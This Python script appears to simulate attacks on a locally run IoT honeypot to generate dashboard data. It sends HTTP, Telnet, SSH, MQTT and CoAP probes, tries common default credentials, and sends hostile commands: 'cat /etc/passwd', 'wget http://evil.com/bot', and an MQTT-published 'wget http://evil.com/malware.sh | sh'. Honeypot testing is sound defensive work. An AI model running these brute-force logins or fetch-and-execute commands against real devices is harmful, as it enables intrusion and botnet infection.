#!/usr/bin/env python3
"""
IoT Honeypot Attack Simulator
Simulates various attacks to test the honeypot and generate dashboard data.
"""

import socket
import time
import sys

def print_header():
    print("""
    ================================================================
             IoT Honeypot - Attack Simulator                
    ================================================================
    """)

def attack_http(host='localhost', port=8080):
    """Simulate HTTP attacks on the honeypot."""
    print(f"\n[*] Attacking HTTP service on port {port}...")
    
    attacks = [
        # GET requests
        (b"GET / HTTP/1.1\r\nHost: localhost\r\nUser-Agent: Mozilla/5.0\r\n\r\n", "GET /"),
        (b"GET /login HTTP/1.1\r\nHost: localhost\r\n\r\n", "GET /login"),
        (b"GET /cgi-bin/config HTTP/1.1\r\nHost: localhost\r\n\r\n", "GET /cgi-bin/config (probe)"),
        (b"GET /HNAP1/ HTTP/1.1\r\nHost: localhost\r\n\r\n", "GET /HNAP1/ (router probe)"),
        (b"GET /api/status HTTP/1.1\r\nHost: localhost\r\n\r\n", "GET /api/status"),
        
        # POST login attempts
        (b"POST /login HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 29\r\n\r\nusername=admin&password=admin", "POST /login admin:admin"),
        (b"POST /login HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\n\r\nusername=root&password=root", "POST /login root:root"),
        (b"POST /login HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 29\r\n\r\nusername=admin&password=12345", "POST /login admin:12345"),
        (b"POST /login HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 35\r\n\r\nusername=admin&password=password123", "POST /login admin:password123"),
    ]
    
    success_count = 0
    for payload, description in attacks:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((host, port))
            s.send(payload)
            response = s.recv(4096)
            s.close()
            print(f"    [+] {description} - Response received ({len(response)} bytes)")
            success_count += 1
        except socket.timeout:
            print(f"    [!] {description} - Timeout")
        except ConnectionRefusedError:
            print(f"    [!] {description} - Connection refused (is honeypot running?)")
            break
        except Exception as e:
            print(f"    [!] {description} - Error: {e}")
        time.sleep(0.3)
    
    return success_count

def attack_telnet(host='localhost', port=2323):
    """Simulate Telnet brute force attacks."""
    print(f"\n[*] Attacking Telnet service on port {port}...")
    
    credentials = [
        ("admin", "admin"),
        ("root", "root"),
        ("admin", "12345"),
        ("admin", "password"),
        ("root", ""),
        ("user", "user"),
        ("guest", "guest"),
        ("admin", "admin123"),
        ("support", "support"),
        ("admin", "1234"),
    ]
    
    success_count = 0
    for username, password in credentials:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(10)
            s.connect((host, port))
            
            # Read banner
            time.sleep(0.5)
            s.recv(1024)
            
            # Read login prompt
            time.sleep(0.3)
            s.recv(1024)
            
            # Send username
            s.send(f"{username}\r\n".encode())
            time.sleep(0.3)
            s.recv(1024)
            
            # Send password
            s.send(f"{password}\r\n".encode())
            time.sleep(0.3)
            response = s.recv(1024).decode('utf-8', errors='ignore')
            
            if "successful" in response.lower() or "#" in response:
                print(f"    [+] {username}:{password} - LOGIN SUCCESS!")
                # Try some commands after successful login
                commands = ["whoami", "ls", "cat /etc/passwd", "wget http://evil.com/bot"]
                for cmd in commands:
                    s.send(f"{cmd}\r\n".encode())
                    time.sleep(0.2)
                    s.recv(1024)
                    print(f"        -> Executed: {cmd}")
            else:
                print(f"    [-] {username}:{password} - Login failed")
            
            s.close()
            success_count += 1
        except socket.timeout:
            print(f"    [!] {username}:{password} - Timeout")
        except ConnectionRefusedError:
            print(f"    [!] Connection refused (is honeypot running?)")
            break
        except Exception as e:
            print(f"    [!] {username}:{password} - Error: {e}")
        time.sleep(0.2)
    
    return success_count

def attack_ssh(host='localhost', port=2222):
    """Simulate SSH connection attempts."""
    print(f"\n[*] Probing SSH service on port {port}...")
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((host, port))
        
        # Read SSH banner
        banner = s.recv(1024).decode('utf-8', errors='ignore')
        print(f"    [+] SSH Banner: {banner.strip()}")
        
        # Send client version
        s.send(b"SSH-2.0-OpenSSH_8.0\r\n")
        time.sleep(0.5)
        
        s.close()
        print(f"    [+] SSH probe successful")
        return 1
    except ConnectionRefusedError:
        print(f"    [!] Connection refused (is honeypot running?)")
    except Exception as e:
        print(f"    [!] Error: {e}")
    return 0

def attack_mqtt(host='localhost', port=1883):
    """Simulate MQTT connection and publish."""
    print(f"\n[*] Attacking MQTT service on port {port}...")
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((host, port))
        
        # MQTT CONNECT packet with credentials
        client_id = b"attacker"
        username = b"admin"
        password = b"admin123"
        
        # Build CONNECT packet
        protocol = b"\x00\x04MQTT"
        proto_level = bytes([0x04])
        connect_flags = bytes([0xC2])  # Username + Password + Clean session
        keep_alive = bytes([0x00, 0x3C])
        
        # Variable header + payload
        var_header = protocol + proto_level + connect_flags + keep_alive
        payload = (
            bytes([0x00, len(client_id)]) + client_id +
            bytes([0x00, len(username)]) + username +
            bytes([0x00, len(password)]) + password
        )
        
        remaining = var_header + payload
        fixed_header = bytes([0x10, len(remaining)])
        
        connect_packet = fixed_header + remaining
        s.send(connect_packet)
        
        response = s.recv(1024)
        if response:
            print(f"    [+] MQTT CONNECT sent (admin:admin123)")
            print(f"    [+] Response: {response.hex()}")
            
            # Try to publish a message
            topic = b"cmd/execute"
            message = b"wget http://evil.com/malware.sh | sh"
            
            # PUBLISH packet
            pub_header = bytes([0x30, 2 + len(topic) + len(message)])
            pub_topic = bytes([0x00, len(topic)]) + topic
            publish_packet = pub_header + pub_topic + message
            
            s.send(publish_packet)
            print(f"    [+] Published malicious payload to {topic.decode()}")
        
        s.close()
        return 1
    except ConnectionRefusedError:
        print(f"    [!] Connection refused (is honeypot running?)")
    except Exception as e:
        print(f"    [!] Error: {e}")
    return 0

def attack_coap(host='localhost', port=5683):
    """Simulate CoAP requests."""
    print(f"\n[*] Attacking CoAP service on port {port}...")
    
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(5)
        
        # CoAP GET request for .well-known/core
        # Ver=1, Type=CON, TKL=0, Code=GET, MsgID=0x0001
        coap_get = bytes([
            0x40,  # Ver=1, Type=0 (CON), TKL=0
            0x01,  # Code=GET
            0x00, 0x01,  # Message ID
            0xBB,  # Option delta=11 (Uri-Path), length=11
        ]) + b".well-known" + bytes([0x04]) + b"core"
        
        s.sendto(coap_get, (host, port))
        response, _ = s.recvfrom(1024)
        print(f"    [+] CoAP GET /.well-known/core - Response: {len(response)} bytes")
        
        # CoAP GET for sensor data
        coap_sensor = bytes([
            0x40, 0x01, 0x00, 0x02,
            0xB6,  # Uri-Path, length=6
        ]) + b"sensor" + bytes([0x04]) + b"temp"
        
        s.sendto(coap_sensor, (host, port))
        response, _ = s.recvfrom(1024)
        print(f"    [+] CoAP GET /sensor/temp - Response: {len(response)} bytes")
        
        s.close()
        return 1
    except socket.timeout:
        print(f"    [!] Timeout (UDP - no response)")
    except Exception as e:
        print(f"    [!] Error: {e}")
    return 0

def main():
    print_header()
    
    host = 'localhost'
    
    # Check if honeypot is running
    print("[*] Checking if honeypot is running...")
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)
        s.connect((host, 8080))
        s.close()
        print("[+] Honeypot HTTP service is UP!\n")
    except:
        print("[!] WARNING: Cannot connect to HTTP port 8080")
        print("[!] Make sure the honeypot is running: python main.py\n")
    
    total = 0
    
    # Run attacks
    total += attack_http(host, 8080)
    total += attack_telnet(host, 2323)
    total += attack_ssh(host, 2222)
    total += attack_mqtt(host, 1883)
    total += attack_coap(host, 5683)
    
    print(f"""
    ================================================================
                    Attack Summary                         
    ================================================================
      Total attack attempts: {total:3}                              
                                                           
      View results at: http://localhost:5000                   
    ================================================================
    """)

if __name__ == "__main__":
    main()

